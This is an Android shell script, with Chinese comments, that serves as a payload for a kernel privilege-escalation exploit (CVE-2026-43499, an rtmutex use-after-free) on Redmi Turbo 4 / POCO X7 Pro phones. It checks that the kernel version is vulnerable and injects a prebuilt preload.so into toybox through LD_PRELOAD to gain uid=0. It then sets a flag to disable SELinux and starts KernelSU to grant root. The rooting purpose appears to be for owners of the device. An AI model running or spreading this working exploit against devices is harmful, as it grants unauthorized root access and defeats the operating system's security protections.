#!/system/bin/sh
# Redmi Turbo 4 / POCO X7 Pro（rodin）· CVE-2026-43499（rtmutex UAF）临时提权载荷
# 来源：woshimaniubi8/CVE-2026-43499-root-KernelSU（rodin 预编译 preload.so，GPL-3.0）
# 原理：LD_PRELOAD 注入 toybox，利用 rtmutex UAF 把当前进程 patch 成 uid=0，并由内嵌 ksud
#       以 late-load 模式拉起 KernelSU（越狱模式）；重启失效，不改分区。
set -u
DIR="${NAIWA_PAYLOAD_DIR:-$(cd "$(dirname "$0")" && pwd)}"
cd "$DIR" || exit 1

REL="$(uname -r)"
echo "[43499] kernel=$REL model=${NAIWA_MODEL:-?} device=${NAIWA_DEVICE:-?}"

# 仅 6.6 内核；CVE-2026-43499 在 6.6.140 修复（需 < 6.6.140），超出直接跳过
case "$REL" in
  6.6.*) ;;
  *) echo "[43499][!] 仅适用于 6.6 内核（当前 $REL）→ 跳过"; exit 2 ;;
esac
PATCH="$(printf '%s' "$REL" | sed -n 's/^6\.6\.\([0-9][0-9]*\).*/\1/p')"
if [ -n "$PATCH" ] && [ "$PATCH" -ge 140 ]; then
  echo "[43499][!] 内核 6.6.$PATCH 已含修复（需 < 6.6.140）→ 跳过"
  exit 3
fi

[ -f preload.so ] || { echo "[43499][!] 缺少 preload.so"; exit 4; }
chmod 755 preload.so 2>/dev/null || true

if timeout 6 su -c id 2>/dev/null | grep -q 'uid=0'; then
  echo "[43499] su 已可用"
  echo "KSU_STATE READY"
  exit 0
fi

PKG="${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"
export KSUD_LATE_LOAD=1
export KSUD_ALLOW_SHELL=1
export KSUD_PACKAGE="$PKG"
export KSUD_DST=/data/local/tmp/ksud
export KSUD_SKIP_WRITE=0
export KSUD_DEFER_TO_PARENT=1
export ROOT_PATCH_SELF=1
export DISABLE_SELINUX=1
export KSUD_LOG=/data/local/tmp/ksud.log

echo "[43499] 注入 preload.so 触发提权（manager=$PKG）…"
OUT="$(LD_PRELOAD="$DIR/preload.so" /system/bin/toybox id 2>&1)"
RC=$?
printf '%s\n' "$OUT" | sed 's/^/[43499] /'

SELF_OK=0
if printf '%s' "$OUT" | grep -q 'uid=0'; then
  SELF_OK=1
  echo "[43499] 当前进程已 patch 为 uid=0（rc=$RC）"
else
  echo "[43499][!] preload 注入后未拿到 uid=0（rc=$RC），尝试直接执行内嵌 ksud late-load…"
  if [ -x /data/local/tmp/ksud ]; then
    /data/local/tmp/ksud late-load --allow-shell --package-name "$PKG" 2>&1 | sed 's/^/[43499] /'
  fi
fi

# 等待内核模块加载并校验 su（最多 8 秒）
OK=0
i=0
while [ "$i" -lt 8 ]; do
  SID="$(timeout 6 su -c id 2>&1)"
  if printf '%s' "$SID" | grep -q 'uid=0'; then
    OK=1
    echo "[43499] su: $SID"
    break
  fi
  i=$((i + 1))
  sleep 1
done

if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
  echo "[43499] kernelsu LKO 已加载"
fi

if [ "$OK" = "1" ] || [ "$SELF_OK" = "1" ]; then
  echo "[43499] KSU_STATE READY"
  echo "KSU_STATE READY"
  exit 0
fi

if [ -f /data/local/tmp/ksud.preload.log ] || [ -f /data/local/tmp/ksud.log ]; then
  tail -n 20 /data/local/tmp/ksud.preload.log /data/local/tmp/ksud.log 2>/dev/null | sed 's/^/[43499] /'
fi
echo "[43499][!] 未检测到可用的 su / KernelSU 接管 → 载荷失败"
exit 1
